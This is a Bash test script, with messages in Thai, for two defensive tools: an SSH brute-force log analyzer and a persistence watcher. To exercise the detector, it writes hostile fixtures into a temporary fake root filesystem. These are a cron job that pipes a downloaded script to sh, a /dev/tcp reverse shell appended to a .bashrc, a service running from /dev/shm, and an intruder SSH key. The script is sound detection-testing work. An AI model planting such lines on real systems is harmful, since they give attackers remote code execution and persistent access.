#!/usr/bin/env bash
set -euo pipefail

RED=$'\033[0;31m'; GREEN=$'\033[0;32m'; YELLOW=$'\033[1;33m'
CYAN=$'\033[0;36m'; BOLD=$'\033[1m'; RESET=$'\033[0m'

SCRIPT_DIR="$(cd "$(dirname "$(readlink -f "${BASH_SOURCE[0]}")")" && pwd)"
ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
DATA="$SCRIPT_DIR/data"
WORK="$(mktemp -d)"
OUT="$WORK/out.txt"
PASS=0
FAIL=0

cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT

log()  { printf '%s[*]%s %s\n' "$CYAN" "$RESET" "$1"; }
ok()   { printf '%s[+]%s %s\n' "$GREEN" "$RESET" "$1"; }
warn() { printf '%s[!]%s %s\n' "$YELLOW" "$RESET" "$1"; }
die()  { printf '%s[x]%s %s\n' "$RED" "$RESET" "$1" >&2; exit 1; }

usage() {
    cat <<'EOF'
Usage: tests/run-detect-tests.sh [-h]
  สร้าง loganalyzer แล้วทดสอบ detection กับ log สังเคราะห์ใน tests/data
  LOGANALYZER=<path>   ใช้ binary ที่ build ไว้แล้วแทนการ compile ใหม่
EOF
}

case "${1:-}" in
    -h|--help) usage; exit 0 ;;
    "") ;;
    *) die "ไม่รู้จัก option: $1" ;;
esac

BIN="${LOGANALYZER:-}"
if [ -z "$BIN" ]; then
    command -v g++ >/dev/null 2>&1 || die "ไม่พบ g++"
    BIN="$WORK/loganalyzer"
    log "compile loganalyzer"
    g++ -std=c++17 -Wall -Wextra -O2 -o "$BIN" "$ROOT/tools/loganalyzer.cpp"
fi
[ -x "$BIN" ] || die "ไม่พบ binary: $BIN"

RC=0

run_case() {
    local name="$1"; shift
    local want_rc="$1"; shift
    log "case: $name"
    set +e
    "$BIN" "$@" 2>&1 | sed $'s/\033\\[[0-9;]*m//g' > "$OUT"
    RC="${PIPESTATUS[0]}"
    set -e
    if [ "$RC" -eq "$want_rc" ]; then
        ok "exit code = $want_rc"; PASS=$((PASS+1))
    else
        warn "exit code = $RC (ต้องการ $want_rc)"; FAIL=$((FAIL+1))
    fi
}

expect() {
    if grep -Eq -- "$1" "$OUT"; then
        ok "พบ: $1"; PASS=$((PASS+1))
    else
        warn "ไม่พบ: $1"; FAIL=$((FAIL+1))
    fi
}

reject() {
    if grep -Eq -- "$1" "$OUT"; then
        warn "ไม่ควรพบ: $1"; FAIL=$((FAIL+1))
    else
        ok "ไม่พบ (ถูกต้อง): $1"; PASS=$((PASS+1))
    fi
}

run_case "journald-format log, default thresholds" 2 --auth --source "$DATA/ssh_journal.log"
expect 'SSH-BRUTE-01 T1110\.001 [A-Z]+ ip=192\.0\.2\.10 failures=12 users=2 '
expect 'SSH-BRUTE-01 T1110\.001 [A-Z]+ ip=198\.51\.100\.99 failures=10 '
expect 'SSH-BRUTE-01 T1110\.001 [A-Z]+ ip=192\.0\.2\.150 failures=10 '
expect 'SSH-SPRAY-01 T1110\.003 [A-Z]+ ip=198\.51\.100\.23 failures=8 users=8 '
expect 'SSH-SUCCESS-AFTER-FAIL-01 T1078 HIGH ip=203\.0\.113\.5 failures=7 users=1 .* user=alice method=password'
reject '\[ALERT\].* ip=192\.0\.2\.77 '
reject '\[ALERT\].* ip=192\.0\.2\.88 '
reject '\[ALERT\].* ip=192\.0\.2\.250 '
expect 'Alerts: 5'

run_case "classic syslog format" 2 --auth --source "$DATA/ssh_syslog.log"
expect 'SSH-BRUTE-01 T1110\.001 [A-Z]+ ip=192\.0\.2\.10 failures=10 '
reject '\[ALERT\].* ip=192\.0\.2\.55 '

run_case "benign log produces no alert" 0 --auth --source "$DATA/ssh_benign.log"
expect 'ไม่พบ SSH brute force'
reject '\[ALERT\]'

run_case "higher threshold suppresses brute force" 2 --auth --source "$DATA/ssh_journal.log" --threshold 20
reject 'SSH-BRUTE-01'
expect 'SSH-SPRAY-01'
expect 'SSH-SUCCESS-AFTER-FAIL-01'

run_case "wider window catches slow brute force" 2 --auth --source "$DATA/ssh_journal.log" --window 3600
expect 'SSH-BRUTE-01 T1110\.001 [A-Z]+ ip=192\.0\.2\.88 '

run_case "stdin source" 2 --auth --source - < "$DATA/ssh_journal.log"
expect 'Source +: stdin'

run_case "missing file is an error" 1 --auth --source "$WORK/does-not-exist.log"
run_case "invalid threshold is an error" 1 --auth --source "$DATA/ssh_journal.log" --threshold abc

PW="${PERSISTWATCH:-}"
if [ "$(uname -s)" != "Linux" ]; then
    warn "ข้ามการทดสอบ persistwatch (ต้องรันบน Linux เพราะใช้ permission และ owner จริง)"
else
    if [ -z "$PW" ]; then
        PW="$WORK/persistwatch"
        log "compile persistwatch"
        g++ -std=c++17 -Wall -Wextra -O2 -o "$PW" "$ROOT/tools/persistwatch.cpp"
    fi
    [ -x "$PW" ] || die "ไม่พบ binary: $PW"

    FAKE="$WORK/fakeroot"
    DB="$WORK/persist.baseline"
    mkdir -p "$FAKE/etc/cron.d" "$FAKE/etc/profile.d" "$FAKE/etc/systemd/system/multi-user.target.wants" \
             "$FAKE/root" "$FAKE/home/alice/.ssh"
    printf '17 * * * * root run-parts /etc/cron.hourly\n' > "$FAKE/etc/crontab"
    printf '0 3 * * * root /usr/bin/true\n' > "$FAKE/etc/cron.d/backup"
    printf 'export EDITOR=vim\n' > "$FAKE/etc/profile"
    printf 'export LANG=en_US.UTF-8\n' > "$FAKE/etc/profile.d/locale.sh"
    printf '[Service]\nExecStart=/usr/bin/true\n' > "$FAKE/etc/systemd/system/foo.service"
    ln -s ../foo.service "$FAKE/etc/systemd/system/multi-user.target.wants/foo.service"
    printf 'alias ls="ls --color"\n' > "$FAKE/root/.bashrc"
    printf 'alias ls="ls --color"\n' > "$FAKE/home/alice/.bashrc"
    printf 'ssh-ed25519 AAAAEXAMPLEKEY alice@lab\n' > "$FAKE/home/alice/.ssh/authorized_keys"
    find "$FAKE" -type f -exec chmod 644 {} +

    pw_run() {
        local name="$1" want_rc="$2"; shift 2
        run_case "$name" "$want_rc" "$@"
    }
    BIN_SAVE="$BIN"
    BIN="$PW"

    pw_run "persistwatch baseline" 0 --baseline --root "$FAKE" --db "$DB"
    expect 'บันทึก baseline 9 รายการ'
    if grep -F -q "$(sha256sum "$FAKE/etc/crontab" | cut -d' ' -f1)" "$DB"; then
        ok "SHA-256 ตรงกับ sha256sum"; PASS=$((PASS+1))
    else
        warn "SHA-256 ไม่ตรงกับ sha256sum"; FAIL=$((FAIL+1))
    fi
    pw_run "persistwatch check on unchanged tree" 0 --check --root "$FAKE" --db "$DB"
    expect 'ไม่พบการเปลี่ยนแปลงจาก baseline'
    pw_run "persistwatch scan on clean tree" 0 --scan --root "$FAKE"
    expect 'ไม่พบ indicator'

    printf '* * * * * root curl http://example.com/x.sh | sh\n' > "$FAKE/etc/cron.d/evil"
    printf '* * * * * root true\n' > "$FAKE/etc/cron.d/$(printf 'x\ny')"
    chmod 666 "$FAKE/etc/cron.d/backup"
    printf '[Service]\nExecStart=/dev/shm/.updater\n' > "$FAKE/etc/systemd/system/update.service"
    printf '[Timer]\nOnCalendar=daily\n' > "$FAKE/etc/systemd/system/backup.timer"
    printf 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n' >> "$FAKE/home/alice/.bashrc"
    printf 'alias ll="ls -l"\n' >> "$FAKE/root/.bashrc"
    printf 'ssh-ed25519 AAAAEXAMPLEKEY2 intruder@lab\n' >> "$FAKE/home/alice/.ssh/authorized_keys"
    rm "$FAKE/etc/profile.d/locale.sh"
    find "$FAKE" -type f ! -path '*/cron.d/backup' -exec chmod 644 {} +

    pw_run "persistwatch check after changes" 2 --check --root "$FAKE" --db "$DB"
    expect 'PERSIST-CRON-01 T1053\.003 HIGH change=added path=/etc/cron\.d/evil .*indicator:pipe-to-shell'
    expect 'PERSIST-CRON-01 T1053\.003 HIGH change=modified path=/etc/cron\.d/backup .*mode:0644>0666;world-writable'
    expect 'PERSIST-CRON-01 T1053\.003 MEDIUM change=added path=/etc/cron\.d/x\\ny '
    expect 'PERSIST-SYSTEMD-01 T1543\.002 HIGH change=added path=/etc/systemd/system/update\.service .*indicator:shm-path'
    expect 'PERSIST-SYSTEMD-01 T1543\.002 MEDIUM change=added path=/etc/systemd/system/backup\.timer '
    expect 'PERSIST-SHELLRC-01 T1546\.004 HIGH change=modified path=/home/alice/\.bashrc .*indicator:dev-tcp'
    expect 'PERSIST-SHELLRC-01 T1546\.004 MEDIUM change=modified path=/root/\.bashrc '
    expect 'PERSIST-SSHKEY-01 T1098\.004 MEDIUM change=modified path=/home/alice/\.ssh/authorized_keys '
    expect 'PERSIST-SHELLRC-01 T1546\.004 LOW change=removed path=/etc/profile\.d/locale\.sh '
    reject 'path=/etc/profile '
    reject 'path=/etc/crontab '
    reject 'path=/etc/systemd/system/foo\.service'

    pw_run "persistwatch scan finds indicators without baseline" 2 --scan --root "$FAKE"
    expect 'change=present path=/etc/cron\.d/evil .*indicator:pipe-to-shell'
    expect 'change=present path=/home/alice/\.bashrc .*indicator:dev-tcp'
    reject 'backup\.timer'

    pw_run "persistwatch list" 0 --list --root "$FAKE"
    expect '/etc/crontab'

    pw_run "persistwatch re-baseline then check" 0 --baseline --root "$FAKE" --db "$DB"
    pw_run "persistwatch check after accepting changes" 0 --check --root "$FAKE" --db "$DB"
    pw_run "persistwatch missing baseline is an error" 1 --check --root "$FAKE" --db "$WORK/none.baseline"
    pw_run "persistwatch invalid root is an error" 1 --scan --root "$WORK/none"
    BIN="$BIN_SAVE"
fi

printf '\n%s[*]%s ผ่าน %s / ไม่ผ่าน %s\n' "$CYAN" "$RESET" "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ] || die "detection tests ไม่ผ่าน"
ok "detection tests ผ่านทั้งหมด"
